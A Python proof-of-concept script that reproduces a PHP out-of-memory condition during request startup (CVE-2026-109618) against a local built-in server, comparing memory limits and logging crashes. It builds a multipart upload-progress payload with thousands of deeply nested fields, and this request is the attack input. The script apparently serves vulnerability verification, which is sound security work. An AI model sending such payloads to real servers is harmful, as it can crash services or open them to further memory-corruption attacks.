#!/usr/bin/env python3
"""Controlled verification of the CVE-2026-109618 OOM-during-request-startup condition.

Request A is a multipart upload-progress request with a 1-byte file followed by
many nested fields. The session-progress state is published, then input parsing
exhausts memory_limit. Request B is a small follow-up, to show the worker
survived and ran request shutdown.

The PHP built-in server calls php_request_shutdown() even when
php_request_startup() fails (sapi/cli/php_cli_server.c), which is the
mod_php-like condition described in GHSA-w8hw-w9fx-j79w.

Modes: "8M" (OOM) vs "-1" (control).

Usage:
  verify_109618.py <php-binary> <port> <label> <8M|-1> [repeats]
"""
import argparse
import os
import re
import socket
import subprocess
import sys
import tempfile
import time

B = "----php2shell"
SID = "v618" + "c" * 28


def multipart(n_fields=0, size=1):
    body = (
        f"--{B}\r\nContent-Disposition: form-data; name=\"PHPSESSID\"\r\n\r\n{SID}\r\n"
        f"--{B}\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n"
        f"--{B}\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a\"\r\n\r\n"
    ).encode() + b"A" * size
    for i in range(n_fields):
        nm = f"a{i}" + "[b]" * 63
        body += f"\r\n--{B}\r\nContent-Disposition: form-data; name=\"{nm}\"\r\n\r\nv".encode()
    body += f"\r\n--{B}--\r\n".encode()
    return body


def send(port, body, timeout=40):
    req = (b"POST /index.php HTTP/1.1\r\nHost: 127.0.0.1\r\n"
           b"Content-Type: multipart/form-data; boundary=" + B.encode() + b"\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"Connection: close\r\n\r\n" + body)
    try:
        s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
        s.sendall(req)
        s.settimeout(timeout)
        out = b""
        while True:
            d = s.recv(65536)
            if not d:
                break
            out += d
        s.close()
        return out
    except Exception as e:
        return f"ERROR {e}".encode()


def session_info(path):
    try:
        data = open(path, "r", errors="replace").read()
    except OSError:
        return "absent"
    cl = re.search(r'"content_length";i:(\d+)', data)
    bp = re.search(r'"bytes_processed";i:(\d+)', data)
    done = re.search(r'"done";b:(\d)', data)
    return (f"cl={cl.group(1) if cl else '?'} "
            f"bp={bp.group(1) if bp else '?'} "
            f"done={done.group(1) if done else '?'}")


def one_run(php, port, label, mem, workdir, outdir, run_no):
    webroot = os.path.join(workdir, "webroot")
    save = os.path.join(workdir, "sessions")
    os.makedirs(webroot, exist_ok=True)
    os.makedirs(save, exist_ok=True)
    open(os.path.join(webroot, "index.php"), "w").write('<?php echo "root";')
    for f in os.listdir(save):
        os.unlink(os.path.join(save, f))
    log = os.path.join(workdir, f"618_{label}.log")
    asan_prefix = os.path.join(workdir, f"asan_618_{label}")

    env = os.environ.copy()
    env["ASAN_OPTIONS"] = f"detect_leaks=0:abort_on_error=0:log_path={asan_prefix}"
    cmd = [php,
           "-d", f"memory_limit={mem}",
           "-d", "post_max_size=1G",
           "-d", "max_input_vars=10000000",
           "-d", "max_multipart_body_parts=-1",
           "-d", "auto_globals_jit=0",
           "-d", "display_errors=0",
           "-d", "log_errors=0",
           "-d", f"session.save_path={save}",
           "-d", "session.upload_progress.enabled=1",
           "-d", "session.upload_progress.cleanup=0",
           "-d", "session.upload_progress.min_freq=0",
           "-d", "session.upload_progress.freq=1%",
           "-S", f"127.0.0.1:{port}", "-t", webroot]
    open(log, "w").close()
    with open(log, "wb") as lf:
        p = subprocess.Popen(cmd, stdout=lf, stderr=lf, env=env)
    for _ in range(80):
        try:
            s = socket.create_connection(("127.0.0.1", port), timeout=1)
            s.close()
            break
        except OSError:
            time.sleep(0.1)

    ra = send(port, multipart(10000))
    status = ra.split(b"\r\n", 1)[0].decode("latin1", "replace") if ra else "EMPTY"
    time.sleep(0.4)
    alive = p.poll() is None
    sess = session_info(os.path.join(save, f"sess_{SID}"))
    rb = send(port, multipart(0))
    bstatus = rb.split(b"\r\n", 1)[0].decode("latin1", "replace") if rb else "EMPTY"
    rc = p.poll()
    if rc is None:
        p.terminate()
        try:
            p.wait(timeout=5)
        except subprocess.TimeoutExpired:
            p.kill()

    asan = [f for f in os.listdir(workdir) if f.startswith(f"asan_618_{label}.")]
    logtext = open(log, "r", errors="replace").read()
    crash = ("Segmentation fault" in logtext or "Assertion" in logtext
             or "AddressSanitizer" in logtext)
    line = (f"[{label} run{run_no}] mem={mem:>4} A={status:<28} alive={alive} "
            f"session({sess}) B={bstatus:<24} rc={rc} crash={crash} asan={len(asan)}")
    print(line)
    return line


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("php", help="PHP CLI binary")
    ap.add_argument("port", type=int)
    ap.add_argument("label")
    ap.add_argument("mem", help="memory_limit, e.g. 8M or -1")
    ap.add_argument("repeats", nargs="?", type=int, default=3)
    ap.add_argument("--outdir", default="results")
    a = ap.parse_args()
    os.makedirs(a.outdir, exist_ok=True)
    workdir = tempfile.mkdtemp(prefix=f"v618_{a.label}_")
    out = os.path.join(a.outdir, f"109618-{a.label}-mem{a.mem}.txt")
    lines = [f"# CVE-2026-109618 verification: {a.label}, memory_limit={a.mem}",
             f"# php={a.php}", f"# repeats={a.repeats}"]
    for i in range(1, a.repeats + 1):
        lines.append(one_run(a.php, a.port, a.label, a.mem, workdir, a.outdir, i))
    with open(out, "w") as f:
        f.write("\n".join(lines) + "\n")
    print(f"wrote {out}")


if __name__ == "__main__":
    sys.exit(main())
